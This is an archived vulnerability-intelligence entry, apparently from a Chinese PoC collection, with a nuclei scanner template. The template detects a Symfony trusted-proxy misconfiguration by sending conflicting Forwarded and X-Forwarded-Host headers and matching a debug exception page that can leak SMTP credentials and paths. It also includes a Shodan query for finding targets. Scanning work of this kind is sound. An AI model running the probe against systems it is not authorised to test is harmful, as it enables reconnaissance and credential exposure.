---
title: 'symfony-conflicting-misconfig: Symfony Conflicting Headers - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: sensiolabs
product: symfony
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/symfony/symfony-conflicting-misconfig.yaml
biupoc_url: https://poc.biu.life/ti/WgL3F9MIFEKeTzcPw1l0oIwRc6F4j279wjn-dvZsairx9JVF-L0dTuZHPKTYpNmTYRbl_Y9d_4sNaZnzVxxDd502ItH_Y-9ubByEkj9YtMfn8P_1nMUiW6cfLQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/symfony/symfony-conflicting-misconfig.yaml
- https://s4e.io/tools/symfony-conflicting-headers-information-disclosure-scanner
- https://cve.imfht.com/poc_detail/aa406f18f77f6313de087d82a5a6724b60026675
---

# symfony-conflicting-misconfig: Symfony Conflicting Headers - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WgL3F9MIFEKeTzcPw1l0oIwRc6F4j279wjn-dvZsairx9JVF-L0dTuZHPKTYpNmTYRbl_Y9d_4sNaZnzVxxDd502ItH_Y-9ubByEkj9YtMfn8P_1nMUiW6cfLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：symfony
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A misconfiguration in Symfony’s trusted proxy and header settings could trigger a ConflictingHeadersException when both Forwarded and X-Forwarded-* headers were present. When debug mode was enabled in production, this issue could have exposed sensitive environment details such as SMTP credentials, application paths, or system configuration.

## PoC

```yaml
id: symfony-conflicting-misconfig

info:
  name: Symfony Conflicting Headers - Information Disclosure
  author: wakedxy
  severity: medium
  description: |
    A misconfiguration in Symfony’s trusted proxy and header settings could trigger a ConflictingHeadersException when both Forwarded and X-Forwarded-* headers were present. When debug mode was enabled in production, this issue could have exposed sensitive environment details such as SMTP credentials, application paths, or system configuration.
  reference:
    - https://symfony.com/doc/current/deployment/proxies.html
    - https://owasp.org/Top10/A05_2021-Security_Misconfiguration/
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"Symfony"
  tags: misconfig,symfony,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    headers:
      Forwarded: "for=127.0.0.1;host=oast.me"
      X-Forwarded-Host: "oast.me"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Symfony\\Component\\HttpFoundation\\Exception\\ConflictingHeadersException"

      - type: status
        status:
          - 500
# digest: 4b0a004830460221009e50a9ac191cad4510d3de8a4117b9457fd462b47eb6106c8aa7be986feef56c022100c47bcac141335d13ce567241da8a61c3c8d971678accdf5b9057c2786d5396d2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_symfony-conflicting-misconfig-symfony-conflicting-headers-information-disclosure.yaml`](../../pocs/2025/2025_symfony-conflicting-misconfig-symfony-conflicting-headers-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/symfony/symfony-conflicting-misconfig.yaml
- https://s4e.io/tools/symfony-conflicting-headers-information-disclosure-scanner
- https://cve.imfht.com/poc_detail/aa406f18f77f6313de087d82a5a6724b60026675
